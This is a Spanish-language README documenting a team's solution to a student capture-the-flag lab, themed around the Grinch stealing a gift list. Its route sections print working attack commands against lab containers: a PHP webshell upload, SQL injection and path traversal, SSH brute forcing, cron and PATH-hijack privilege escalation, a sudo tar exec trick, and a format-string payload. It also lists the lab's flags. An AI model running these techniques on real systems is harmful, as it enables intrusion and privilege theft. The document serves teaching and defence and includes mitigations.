# 🎄 Operación Salvad la Navidad — Equipo de renos TIC

![Ilustración de portada: el Grinch se enfrenta a los cuatro renos](capturas/portada-grinch-renos.png)

![Docker](https://img.shields.io/badge/Docker-laboratorio%20aislado-2496ED?logo=docker&logoColor=white) ![2º ASIR](https://img.shields.io/badge/2%C2%BA%20ASIR-Seguridad%20y%20alta%20disponibilidad-1F6FEB) ![CTF](https://img.shields.io/badge/CTF-completado-2EA043) ![Licencia](https://img.shields.io/badge/licencia-CC%20BY--NC--SA%204.0-EF9421?logo=creativecommons&logoColor=white)

> **CTF de 2º ASIR — Seguridad y alta disponibilidad · laboratorio Docker aislado.** Todas las técnicas se han ejecutado en un entorno docente autorizado. No deben usarse fuera de él.

Este repositorio reúne la resolución completa del CTF «Salvad la Navidad». El Grinch robó la Lista de Regalos y la dividió en cuatro fragmentos; el equipo se repartió las cuatro rutas, cada reno documentó su parte con sus propias capturas y, al final, se unieron los fragmentos para descifrar la lista y obtener la flag final.

Este README resume las cuatro rutas, las capturas originales de cada integrante, los comandos y el montaje final. Cada ruta conserva la terminal o el navegador de su titular; **no se han recreado las rutas de los compañeros en la terminal de otro integrante**.

## 🧭 Contenido

- [Resumen ejecutivo y requisitos](#resumen)
- [Equipo y reparto de trabajo](#equipo)
- [Rutas y fragmentos](#rutas)
- [Arquitectura del laboratorio](#arquitectura)
- [Una captura de cada reno](#capturas)
- [Comandos esenciales por ruta](#comandos)
- [Tecnologías y herramientas](#tecnologias)
- [Estructura del repositorio](#estructura)
- [Reproducción](#reproduccion)
- [Alcance y limitaciones](#limitaciones)
- [Mitigaciones y defensa en profundidad](#mitigaciones)
- [Conclusiones y aprendizajes](#conclusiones)
- [Nota legal](#legal)
- [Créditos](#creditos)
- [Licencia y cómo citar](#licencia)

<a id="resumen"></a>

## 🎯 Resumen ejecutivo y requisitos

El equipo completó las **4 rutas** del CTF y la puerta final: **20 flags de ruta** (la flag DNS de Bailarín y Rodolfo es compartida) más la **flag final**, los **4 fragmentos** y la contraseña que descifra la Lista de Regalos.

| Resultado         | Valor                                                                                                                                 |
| ----------------- | ------------------------------------------------------------------------------------------------------------------------------------- |
| Rutas completadas | 4 de 4: Cometa (web), Trueno (sistemas), Bailarín (forense) y Rodolfo (élite)                                                         |
| Flags de ruta     | 20 únicas; 21 entradas en el listado por niveles porque `GRINCH{3xf1ltr4c10n_p0r_dns}` es compartida por Bailarín (B4) y Rodolfo (R3) |
| Fragmentos        | `3f7a2c` (Cometa) · `9b1e04` (Trueno) · `c2d8f1` (Bailarín) · `e07a93` (Rodolfo)                                                      |
| Contraseña final  | `3f7a2c9b1e04c2d8f1e07a93` (concatenación en orden Cometa + Trueno + Bailarín + Rodolfo)                                              |
| Flag final        | `GRINCH{l0s_4_r3n0s_s4lv4r0n_l4_n4v1d4d}`                                                                                             |
| Contexto          | 2º ASIR · Seguridad y alta disponibilidad · 14/12/2026                                                                                |

### Requisitos del proyecto

El briefing original del profesor está incluido en el repositorio: **[`BRIEFING_ALUMNOS.md`](BRIEFING_ALUMNOS.md)**. Sus reglas y objetivos son:

- **Escenario:** el Grinch entra en los sistemas del Polo Norte el 24 de diciembre a las 03:14, roba la Lista de Regalos y la cifra en 4 trozos; el equipo debe recuperarlos antes del amanecer.
- **Cuatro renos, cuatro rutas en paralelo:** 🟢 Cometa (web), 🔵 Trueno (sistemas), 🟡 Bailarín (forense) y 🔴 Rodolfo (élite).
- **Regla del reno:** en cada ruta solo teclea su titular; el resto puede mirar y aconsejar, pero no tocar el teclado. Las ayudas entre rutas y las pistas del marcador cuestan puntos.
- **Progresión:** cada ruta tiene 5 niveles y el último entrega un fragmento; cada flag `GRINCH{...}` se envía al marcador del equipo.
- **Puerta final:** unir los 4 fragmentos en orden (**Cometa + Trueno + Bailarín + Rodolfo**) y seguir `/opt/COMO_DESCIFRAR.txt` para descifrar la Lista de Regalos y obtener la flag final.
- **Laboratorio aislado:** las técnicas solo son legales con autorización por escrito; la puesta en común debe explicar cómo se habría evitado cada fallo.

<a id="equipo"></a>

## 👥 Equipo y reparto de trabajo

| Reno        | Integrante      | Ruta     | Aporte principal                                 |
| ----------- | --------------- | -------- | ------------------------------------------------ |
| 🟢 Cometa   | **Juan Carlos** | Web      | Backup, IDOR, LFI, SQLi, subida `.phtml` y buzón |
| 🔵 Trueno   | **Arian**       | Sistemas | `elfo` → `duende` → `jefe-elfo` → `root`         |
| 🟡 Bailarín | **Nieves**      | Forense  | Logs, persistencia, PCAP, ZIP y línea temporal   |
| 🔴 Rodolfo  | **Adrián**      | Élite    | Reversing, format string, pivoting y TOCTOU      |

<a id="rutas"></a>

## 🧩 Rutas y fragmentos

| Ruta          | Reno     | Integrante  |       Niveles | Fragmento |
| ------------- | -------- | ----------- | ------------: | --------- |
| RUTA_WEB      | Cometa   | Juan Carlos |             5 | `3f7a2c`  |
| RUTA_SISTEMAS | Trueno   | Arian       |             5 | `9b1e04`  |
| RUTA_FORENSE  | Bailarín | Nieves      |       5 + ZIP | `c2d8f1`  |
| RUTA_ELITE    | Rodolfo  | Adrián      |             5 | `e07a93`  |

La contraseña de la Lista de Regalos es la concatenación ordenada:

```text
Cometa + Trueno + Bailarín + Rodolfo
3f7a2c + 9b1e04 + c2d8f1 + e07a93
3f7a2c9b1e04c2d8f1e07a93
```

El descifrado se realizó con OpenSSL (AES-256-CBC + PBKDF2). La salida contiene la flag final.

<details>
<summary>⚠️ Spoilers: flags por ruta y flag final</summary>

```text
COMETA
  C1  GRINCH{r0b0ts_txt_n0_gu4rd4_s3cr3t0s}
  C2  GRINCH{1d0r_l4_c4rt4_d3l_gr1nch}
  C3  GRINCH{tr4v3s14_p0r_l4_ch1m3n34}
  C4  GRINCH{sql1_3n_3l_p4n3l_d3l_gr1nch}
  C5  GRINCH{phtml_3s_un_r3g4l0_3nv3n3n4d0}
  FRAGMENTO 1: 3f7a2c

TRUENO
  T1  GRINCH{f1ch3r0s_0cult0s_d3l_3lf0}
  T2  GRINCH{cr0n_777_p1v0t3_4_du3nd3}
  T3  GRINCH{grup0_4lmac3n_v3_3l_1nv3nt4r10}
  T4  GRINCH{path_hij4ck_d3l_1nv3nt4r10}
  T5  GRINCH{sud0_tar_ch3ck_g7f0b1ns}
  FRAGMENTO 2: 9b1e04

BAILARÍN
  B1  GRINCH{becario_10.13.37.66_0314}
  B2  GRINCH{lf1_d3sd3_v3r_php}
  B3  GRINCH{p3rs1st3nc14_cr0n_y_ll4v3_ssh}
  B4  GRINCH{3xf1ltr4c10n_p0r_dns}
  B5  GRINCH{cr3d3nc14l3s_3n_cl4r0_http}
  ZIP GRINCH{l1n34_t3mp0r4l_d3l_4t4qu3}
  FRAGMENTO 3: c2d8f1

RODOLFO
  R1  GRINCH{r3v3rs1ng_d3l_tr1n30}
  R2  GRINCH{f0rm4t_str1ng_3n_3l_buz0n}
  R3  GRINCH{3xf1ltr4c10n_p0r_dns}
  R4  GRINCH{p1v0t1ng_4l_t4ll3r_1nt3rn0}
  R5  GRINCH{r4c3_c0nd1t10n_t0ct0u_g4n4d4}
  FRAGMENTO 4: e07a93

FINAL
  GRINCH{l0s_4_r3n0s_s4lv4r0n_l4_n4v1d4d}
```

Las contraseñas de laboratorio y las del ZIP/HTTP se han sustituido por marcadores. Las flags son el resultado del reto. La flag DNS `GRINCH{3xf1ltr4c10n_p0r_dns}` es compartida por Bailarín (B4) y Rodolfo (R3).

![Montaje final de los cuatro fragmentos y descifrado de la Lista de Regalos](capturas/final-lista-regalos.png)

</details>

<a id="arquitectura"></a>

## 🗺️ Arquitectura del laboratorio

El entorno `grinch-ctf` se despliega con Docker Compose sobre dos redes puente. La caja de herramientas del equipo (`grinch-atacante`) solo está en `polo-net`; `taller-net` es una red interna sin salida y `taller-srv` no publica puertos, por lo que la única forma de llegar es el túnel SSH a través de `trineo-srv`.

```mermaid
flowchart TB
    subgraph host["Equipo · host"]
        browser["Navegador<br/>http://localhost:8080"]
    end

    subgraph polo["polo-net · bridge"]
        atacante["grinch-atacante<br/>caja de herramientas"]
        web["grinch-web<br/>web-regalos · :80"]
        santa["grinch-santa<br/>santa-srv · :22"]
        trineo["grinch-trineo<br/>trineo-srv · :22<br/>dual-homed"]
    end

    subgraph taller["taller-net · internal (sin salida)"]
        taller_srv["grinch-taller<br/>taller-srv · :8080"]
    end

    browser -->|"Cometa · HTTP localhost:8080"| web
    atacante -->|"Cometa · curl a web-regalos"| web
    atacante -->|"Trueno · ssh elfo@santa-srv"| santa
    santa -.->|"Bailarín · evidencias vía docker cp"| atacante
    atacante -->|"Rodolfo · ssh rodolfo@trineo-srv"| trineo
    trineo -->|"Rodolfo · túnel SSH a taller-srv:8080"| taller_srv

    classDef host fill:#2EA043,stroke:#1A5C2A,color:#ffffff
    classDef container fill:#1F6FEB,stroke:#0B3D91,color:#ffffff
    classDef interno fill:#8957E5,stroke:#4C2889,color:#ffffff
    class browser host
    class atacante,web,santa,trineo container
    class taller_srv interno
```

- **Puertos publicados en el host:** `8080 → web-regalos:80`, `2222 → santa-srv:22` y `2223 → trineo-srv:22`.
- **Red interna:** `taller-srv` solo es alcanzable desde `trineo-srv`; el acceso se hace con `ssh -fN -L 9080:taller-srv:8080 rodolfo@trineo-srv` y `curl http://localhost:9080/`.
- **Evidencias:** la ruta Bailarín copia `/opt/evidencias` y `/var/log/auth.log` desde `grinch-santa` con `docker cp` y trabaja sobre copias verificadas con SHA-256.

<a id="capturas"></a>

## 🖼️ Una captura de cada reno

Las capturas pertenecen a la terminal o al navegador de cada integrante. Se muestran aquí como resumen; cada ruta conserva su secuencia completa en las capturas de su autor.

### 🟢 Cometa — Juan Carlos

![Cometa: carta 77 del Grinch](capturas/cometa-03-idor.png)

_Captura original de Juan Carlos: IDOR en la carta 77._

### 🔵 Trueno — Arian

![Trueno: reconocimiento como elfo](capturas/trueno-01-acceso.png)

_Captura original de Arian: reconocimiento como elfo y binarios SUID._

### 🟡 Bailarín — Nieves

![Bailarín: auth.log](capturas/bailarin-02-auth.png)

_Captura original de Nieves: autenticaciones SSH y sudo en `auth.log`._

### 🔴 Rodolfo — Adrián

![Rodolfo: format string y diario](capturas/rodolfo-01-format.png)

_Captura original de Adrián: format string y diario del Grinch._

<a id="comandos"></a>

## ⚙️ Comandos esenciales por ruta

Resumen mínimo y reproducible de cada ruta. Las contraseñas de laboratorio se muestran como marcadores (`<...>`); las flags y los fragmentos sí se conservan. Los detalles completos están en las capturas de cada reno.

<details>
<summary>🟢 Cometa — Juan Carlos (Web)</summary>

```bash
# 1. Reconocimiento: backup expuesto y config.php.bak
curl -s http://localhost:8080/robots.txt
curl -s http://localhost:8080/backup-elfos/
curl -s http://localhost:8080/backup-elfos/config.php.bak

# 2. IDOR en cartas.php (sesión como elfo; clave redactada)
curl -s -c /tmp/cometa.cookies \
  -d "usuario=elfo&clave=<CLAVE_ELFO>" \
  http://localhost:8080/login.php
for i in $(seq 1 200); do
  curl -s -b /tmp/cometa.cookies \
    "http://localhost:8080/cartas.php?id=$i" | grep -q "no existe" \
    || echo "ID $i existe"
done
curl -s -b /tmp/cometa.cookies "http://localhost:8080/cartas.php?id=77"

# 3. LFI / path traversal en la plantilla de tarjetas
curl -s "http://localhost:8080/ver.php?plantilla=../../../../opt/grinch/plan.txt"

# 4. SQLi en el login del panel del Grinch
curl -s -c /tmp/panel.cookies \
  -d "usuario=x' OR 1=1-- -&clave=x" \
  http://localhost:8080/grinch-panel/index.php
curl -s -b /tmp/panel.cookies http://localhost:8080/grinch-panel/panel.php

# 5. Subida .phtml y ejecución de /usr/local/bin/abrir-buzon
echo '<?php system($_GET["c"]); ?>' > /tmp/shell.phtml
curl -s -b /tmp/panel.cookies \
  -F "foto=@/tmp/shell.phtml;filename=shell.phtml" \
  http://localhost:8080/grinch-panel/panel.php
curl -s "http://localhost:8080/grinch-panel/fotos/shell.phtml?c=id"
curl -s "http://localhost:8080/grinch-panel/fotos/shell.phtml?c=/usr/local/bin/abrir-buzon"
```

**Fragmento 1 de 4:** `3f7a2c`.

</details>

<details>
<summary>🔵 Trueno — Arian (Sistemas)</summary>

```bash
# 1. Contraseña débil de elfo: diccionario temático y acceso SSH
nmap -sV -p- santa-srv
hydra -l elfo -P /opt/wordlist-renos.txt ssh://santa-srv
ssh elfo@santa-srv
cat /home/elfo/.config/.notas/.pista

# 2. Cron 777: de elfo a duende
ls -l /opt/mantenimiento/limpieza.sh
cat /etc/cron.d/mantenimiento
echo 'cp /bin/bash /tmp/bash_duende; chmod 4755 /tmp/bash_duende' \
  >> /opt/mantenimiento/limpieza.sh
sleep 65
ls -la /tmp/bash_duende
/tmp/bash_duende -p
id
cat /home/duende/apuntes.txt

# 3. Sesión completa como duende (con grupo almacén) e inventario
mkdir -p /home/duende/.ssh
chmod 700 /home/duende/.ssh
echo "<clave publica>" > /home/duende/.ssh/authorized_keys
chmod 600 /home/duende/.ssh/authorized_keys
ssh -i /root/.ssh/id_duende duende@santa-srv
cat /srv/almacen/.flag
/usr/local/bin/inventario

# 4. PATH hijacking en binario SUID: de duende a jefe-elfo
mkdir -p /tmp/evil
cat > /tmp/evil/tar <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/bash_jefe
chmod 4755 /tmp/bash_jefe
id > /tmp/jefe_id
cat /home/jefe-elfo/.flag > /tmp/jefe_flag
EOF
chmod +x /tmp/evil/tar
PATH=/tmp/evil:$PATH /usr/local/bin/inventario
/tmp/bash_jefe -p
id
cat /home/jefe-elfo/.flag

# 5. sudo tar (GTFOBins): de jefe-elfo a root
sudo -n tar -cf /dev/null /dev/null \
  --checkpoint=1 \
  --checkpoint-action=exec='cat /root/fragmento_trueno.txt'
```

**Fragmento 2 de 4:** `9b1e04`.

</details>

<details>
<summary>🟡 Bailarín — Nieves (Forense)</summary>

```bash
# Cadena de custodia: copiar evidencias y verificar hashes
docker cp grinch-santa:/opt/evidencias/. ~/forense/evidencias/
docker cp grinch-santa:/var/log/auth.log ~/forense/evidencias/
sha256sum ~/forense/evidencias/*

# auth.log y access.log: acceso SSH, sudo, reconocimiento y explotación web
grep -E 'sshd|sudo' ~/forense/evidencias/auth.log
grep '10.13.37.66' ~/forense/evidencias/access.log
grep -o 'GRINCH{[^}]*}' ~/forense/evidencias/access.log | sort -u

# Persistencia: cron oculto y clave SSH sospechosa
cat ~/forense/evidencias/cron_trampa
cat ~/forense/evidencias/authorized_keys_sospechoso

# PCAP: consultas DNS de exfiltración y credenciales HTTP en claro
tshark -r ~/forense/evidencias/capture_dns.pcap -T fields -e dns.qry.name
tshark -r ~/forense/evidencias/capture_http.pcap -q -z follow,tcp,ascii,0
```

Decodificación base32 del mensaje exfiltrado por DNS:

```python
import base64
partes = [
    "orqwy3dfoiwxg4twhi4daobqebwwky",
    "3bnzuwg3zaf4qhi5lomvwduiddnbux",
    "gzlmebxsa43tnaqc2tbahaydqmb2or",
    "qwy3dfoiwxg4twhi4daobqeaxcar2s",
    "jfhegsd3gn4gmmlmorzdiyzrgbxf64",
    "bqojpwi3ttpu",
]
s = "".join(partes).upper()
print(base64.b32decode(s + "=" * (-len(s) % 8)).decode())
```

El ZIP `fragmento_bailarin.zip` usa ZipCrypto y su contraseña se deriva de la línea temporal con el patrón `<usuario>_<HHMM>` (usuario `becario`, hora `0314`); el valor literal se omite.

**Fragmento 3 de 4:** `c2d8f1`.

</details>

<details>
<summary>🔴 Rodolfo — Adrián (Élite)</summary>

```bash
# 1. Reconocimiento: trineo-srv resuelve, taller-srv no
getent hosts trineo-srv
getent hosts taller-srv
ls -l /opt/
strings /opt/trineo | grep clave_maestra
echo SantaClaus2026 | /opt/trineo   # señuelo: no arranca el trineo

# 2. Reversing de /opt/trineo: clave XOR de 5 bytes y 18 caracteres
objdump -d -M intel --no-show-raw-insn /opt/trineo | grep -E '2010|2020|xor|cmp'
python3 - <<'PY'
d = open('/opt/trineo', 'rb').read()
k = d[0x2010:0x2015]
e = d[0x2020:0x2032]
clave = bytes((((e[i] - 7 * i) & 0xff) ^ k[i % 5]) for i in range(18))
print(clave.decode())
PY
echo '<CLAVE_RODOLFO>' | /opt/trineo
ssh rodolfo@trineo-srv

# 3. Format string en buzon-grinch (SUID de grinch)
id
ls -l /usr/local/bin/buzon-grinch
echo 'AAAABBBB.%p.%p.%p.%p.%p.%p.%p' | /usr/local/bin/buzon-grinch
python3 - <<'PY'
import struct
payload = b"%1$1765c%8$n" + b"AAAA" + struct.pack("<Q", 0x40409c)
# Se envía a /usr/local/bin/buzon-grinch: nivel_confianza = 1765 y shell como grinch.
PY
cp /home/grinch/capture_dns.pcap /tmp/ && chmod 644 /tmp/capture_dns.pcap
# Desde grinch-atacante:
scp rodolfo@trineo-srv:/tmp/capture_dns.pcap .

# 4. Exfiltración DNS en capture_dns.pcap
tshark -r capture_dns.pcap -Y 'dns.flags.response==0' \
  -T fields -e dns.qry.name | grep tunel
# Se concatenan las seis etiquetas base32 y se decodifican como en Bailarín.

# 5. Pivoting al taller interno mediante túnel SSH
ssh -fN -o StrictHostKeyChecking=no -L 9080:taller-srv:8080 rodolfo@trineo-srv
curl -s http://localhost:9080/

# 6. TOCTOU en revisar-juguete (SUID root)
docker history grinch-taller:ctf --no-trunc --format '{{.CreatedBy}}' | grep chpasswd
ssh -J rodolfo@trineo-srv mecanico@taller-srv
ls -l /usr/local/bin/revisar-juguete
# /tmp/race.c intercambia la ruta con renameat2(RENAME_EXCHANGE) mientras revisar-juguete
# comprueba con lstat()/access(), duerme con usleep() y abre como root:
gcc -O2 -o /tmp/race /tmp/race.c && /tmp/race
```

**Fragmento 4 de 4:** `e07a93`.

</details>

<a id="tecnologias"></a>

## 🧰 Tecnologías y herramientas

| Herramienta / tecnología                | Uso en el reto                                                                                                                                                      |
| --------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Docker y Docker Compose**             | Despliegue del laboratorio `grinch-ctf`, redes `polo-net` y `taller-net`, caja de herramientas `grinch-atacante` y copia de evidencias con `docker cp`.             |
| **WSL Ubuntu + zsh + Windows Terminal** | Terminal de las capturas forenses y de la sesión final; `scripts/terminal-shot-zsh.ps1` automatiza capturas limpias con Catppuccin Mocha y JetBrainsMono Nerd Font. |
| **Nmap**                                | Reconocimiento de servicios y puertos de `santa-srv`.                                                                                                               |
| **Hydra**                               | Prueba de diccionario SSH en el laboratorio para demostrar la debilidad de la contraseña de `elfo`.                                                                 |
| **curl**                                | Reconocimiento web, IDOR, LFI, SQLi, subida de la webshell y comprobación del túnel SSH.                                                                            |
| **Apache + PHP**                        | Aplicación web de regalos; la lista negra incompleta permite ejecutar `.phtml` dentro del webroot.                                                                  |
| **OpenSSL**                             | Descifrado de `lista_regalos.enc` con AES-256-CBC y PBKDF2.                                                                                                         |
| **TShark / Wireshark**                  | Análisis de `capture_dns.pcap` y `capture_http.pcap`: exfiltración DNS y credenciales en claro.                                                                     |
| **Python 3**                            | Decodificación base32, payload de format string, extracción del ZIP y script de la carrera TOCTOU (`base64`, `struct`, `zipfile`).                                  |
| **Bash, SSH, cron y sudo**              | Enumeración y escalada en `santa-srv`, pivoting a `taller-srv` y explotación de binarios SUID.                                                                      |
| **GTFOBins**                            | Técnica de `sudo tar` con `--checkpoint-action=exec` para leer el fragmento de Trueno.                                                                              |
| **SHA-256 (`sha256sum`)**               | Verificación de la integridad de las siete evidencias forenses.                                                                                                     |
| **GitHub Markdown + Mermaid**           | Documentación del repositorio y diagrama de arquitectura versionado como código.                                                                                    |

> El repositorio no fija versiones exactas de las imágenes ni de las herramientas: el laboratorio se apoya en las imágenes Docker (`grinch-*:ctf`) que distribuye el profesor y se ejecutó en WSL Ubuntu con zsh.

<a id="estructura"></a>

## 📁 Estructura del repositorio

```text
.
├── README.md
├── BRIEFING_ALUMNOS.md
├── LICENSE
├── .gitignore
├── capturas/
│   ├── portada-grinch-renos.png
│   ├── cometa-03-idor.png
│   ├── trueno-01-acceso.png
│   ├── bailarin-02-auth.png
│   ├── rodolfo-01-format.png
│   └── final-lista-regalos.png
└── scripts/
    ├── LICENSE
    ├── terminal-shot-zsh.ps1
    └── capturas/
        ├── final.sh
        ├── final.txt
        └── final_cmd.txt
```

El archivo `.gitignore` aplica una política de lista blanca: solo versiona lo que aparece en este árbol. Los materiales de trabajo internos y los entregables académicos quedan fuera del repositorio; el informe final en Word (54 páginas y 41 figuras) se entrega aparte.

<a id="reproduccion"></a>

## 🚀 Reproducción

Requisitos: Docker Desktop, WSL Ubuntu y las imágenes Docker que distribuye el profesor.

> Las imágenes del laboratorio (~700 MB) no se incluyen en este repositorio por tamaño. Las capturas de cada ruta sí están incluidas.

```bash
cd <ruta-del-laboratorio>/dist_alumnos
./deploy-alumnos.sh up
```

> El briefing conserva el nombre genérico `deploy.sh`; en la distribución de alumnos el arranque se hace con `./deploy-alumnos.sh up` y la caja de herramientas se abre con `./deploy-alumnos.sh shell`.

La secuencia final, una vez reunidos los fragmentos, se ejecuta dentro de la caja de herramientas (`./deploy-alumnos.sh shell` o `docker exec -it grinch-atacante bash`):

```bash
openssl enc -d -aes-256-cbc -pbkdf2 \
  -in /opt/lista_regalos.enc \
  -pass pass:3f7a2c9b1e04c2d8f1e07a93
```

<a id="limitaciones"></a>

## 🔍 Alcance y limitaciones

- **Entorno docente y estático.** El laboratorio está diseñado para ser reproducible; las imágenes, los logs y los PCAP están preparados para el ejercicio. La flag final solo es válida dentro de este entorno.
- **Sin imagen de disco ni de memoria.** El análisis forense se apoya en siete artefactos de texto, PCAP y ZIP; no hay volcado de disco ni de RAM.
- **Fechas no coincidentes.** `auth.log` se regenera al arrancar el contenedor y las fechas de los PCAP no coinciden con las de los logs. La línea temporal se normaliza por hora y no construye una fecha absoluta única.
- **Capturas.** Algunas capturas de los compañeros son recortes de terminal de baja resolución; la ruta Bailarín se capturó en WSL Ubuntu con zsh personalizado. Las capturas se conservan tal como las aportó su autor, con las credenciales redactadas. La memoria original de Trueno no contiene capturas literales de algunas salidas (`cat` de `/etc/cron.d/mantenimiento`, `apuntes.txt` y `/srv/almacen/.flag`): el informe final lo hace constar y recoge los comandos y resultados en las tablas y anexos.
- **Código de la carrera TOCTOU.** El `/tmp/race.c` incluido en el informe es una versión limpia equivalente, no el fichero original de la sesión; reproduce el intercambio de ruta con `renameat2(RENAME_EXCHANGE)` y el bucle de intentos.
- **Credenciales redactadas.** Las contraseñas de laboratorio, del ZIP y del flujo HTTP se muestran como marcadores (`<...>`); las flags se conservan porque son el resultado del reto.
- **Un titular por ruta.** Cada ruta conserva la terminal o el navegador de su titular; no se han recreado rutas de compañeros en terminales ajenas.
- **Imágenes fuera del repositorio.** Las imágenes Docker (~700 MB) se obtienen del profesor y no se versionan; el repositorio solo contiene documentación, capturas y el script de capturas.

<a id="mitigaciones"></a>

## 🛡️ Mitigaciones y defensa en profundidad

La seguridad del reto no es una lista de fallos aislados: es una cadena. Cometa consiguió credenciales y ejecución web; Trueno convirtió una cuenta de bajo privilegio en root; Bailarín reconstruyó el orden de los hechos; Rodolfo encadenó reversing, format string, pivoting y una condición de carrera. La defensa eficaz consiste en romper esa cadena en varios puntos a la vez.

- **Cometa (web):** retirar los backups del webroot, desactivar el listado (`Options -Indexes`), no guardar secretos en el código, comprobar la propiedad de cada recurso (no confiar en el `id` del cliente), validar las plantillas con lista blanca y `realpath()`, usar consultas preparadas, aplicar una lista blanca de extensiones y almacenar las subidas fuera del webroot con la ejecución deshabilitada. Los binarios setuid deben ser la excepción, no la norma.
- **Trueno (sistemas):** eliminar la autenticación por contraseña en SSH, exigir claves o MFA, limitar intentos con `fail2ban`, usar contraseñas únicas y de alta entropía, permisos `750`/`700` en cron, auditoría de `/etc/cron.d` y de los scripts que ejecuta, rutas absolutas en binarios SUID, `PATH` seguro, reducción de SUID y `sudoers` restringido sin binarios que permitan ejecución arbitraria.
- **Bailarín (forense):** `fail2ban` y alertas de autenticación, auditoría de `authorized_keys` y cron, filtrado de egreso y DNS, TLS/HSTS, prohibición de credenciales en formularios HTTP, cifrado fuerte (AES-256/7z) y gestión de secretos. La monitorización y la correlación con NTP convierten los logs aislados en una línea temporal defendible.
- **Rodolfo (élite):** `printf("%s", entrada)`, compilación con `-Wformat -Wformat-security`, `PIE/ASLR` y `FORTIFY`, retirada de SUID innecesarios, secretos fuera del binario y de las imágenes de contenedor, segmentación real entre redes, no permitir SSH de pivote desde cualquier origen y, frente al TOCTOU, `open` + `fstat`/`O_NOFOLLOW` en lugar de `access()`.

La lección transversal es que ningún control aislado es suficiente: la combinación de contraseñas fuertes, mínimo privilegio, permisos correctos, validación de entrada, segmentación, TLS y monitorización habría obligado al Grinch a dejar más rastro y habría reducido su ventana de oportunidad.

<a id="conclusiones"></a>

## 🎓 Conclusiones y aprendizajes

El equipo completó las cuatro rutas y la puerta final. La flag final es `GRINCH{l0s_4_r3n0s_s4lv4r0n_l4_n4v1d4d}`. Las rutas no eran independientes: las credenciales de Cometa alimentaban el acceso al taller de Rodolfo, el PCAP de Bailarín daba la información de pivoting y los cuatro fragmentos solo tenían sentido en orden. El CTF estaba diseñado para que ningún reno pudiera terminarlo solo, y esa es también una lección de arquitectura: la seguridad se entiende siguiendo el flujo entre servicios, identidades y redes.

Un fallo teórico se convierte en cadena explotable cuando se combina con otros: un backup en el webroot, un IDOR, un LFI, una SQLi y una lista negra incompleta terminan en ejecución remota; un cron 777, un SUID y un `sudo tar` terminan en root; un `printf(entrada)` en un binario SUID termina en shell. La defensa en profundidad funciona porque rompe cualquiera de esos eslabones.

El equipo aprendió a documentar con capturas, comandos y hashes, a distinguir lo observado de lo deducido, a trabajar sobre copias y a redactar credenciales y secretos sin publicarlos. También aprendió a coordinarse sin pisar la terminal del compañero: cada ruta conservó a su titular y cada evidencia queda atribuida a su autor. La puesta en común fue tan importante como la explotación: sin ella, los fragmentos habrían quedado sueltos.

<a id="legal"></a>

## ⚖️ Nota legal

Este repositorio documenta un **laboratorio docente aislado**. Las técnicas de reconocimiento, explotación y persistencia descritas no deben aplicarse a sistemas ajenos sin autorización por escrito. El objetivo es aprender a **detectar, contener y prevenir** incidentes reales.

<a id="creditos"></a>

## ✍️ Créditos

- **Juan Carlos** — Ruta Cometa (web).
- **Arian** — Ruta Trueno (sistemas).
- **Nieves** — Ruta Bailarín (forense) y coordinación del equipo.
- **Adrián** — Ruta Rodolfo (élite).

_Práctica de 2º ASIR — Seguridad y alta disponibilidad · curso 2026/2027._

<a id="licencia"></a>

## 📜 Licencia y cómo citar

- **Documentación, diagramas y capturas:** [CC BY-NC-SA 4.0](LICENSE) (Creative Commons Atribución-NoComercial-CompartirIgual 4.0 Internacional).
- **Scripts incluidos en `scripts/`:** [MIT](scripts/LICENSE).

Si reutilizas o adaptas este trabajo con fines educativos no comerciales, cita al equipo y conserva la misma licencia:

> Equipo de renos TIC (2026). _Operación Salvad la Navidad — CTF de 2º ASIR_ [Repositorio de GitHub]. Juan Carlos, Arian, Nieves Casado Vicente y Adrián.

Formato BibTeX:

```bibtex
@misc{renos_tic_salvad_navidad_2026,
  author       = {{Equipo de renos TIC}},
  title        = {Operaci{\'o}n Salvad la Navidad --- CTF de 2º ASIR},
  year         = {2026},
  howpublished = {Repositorio de GitHub},
  note         = {Rutas Cometa, Trueno, Bailar{\'i}n y Rodolfo; contenido CC BY-NC-SA 4.0 y scripts MIT}
}
```

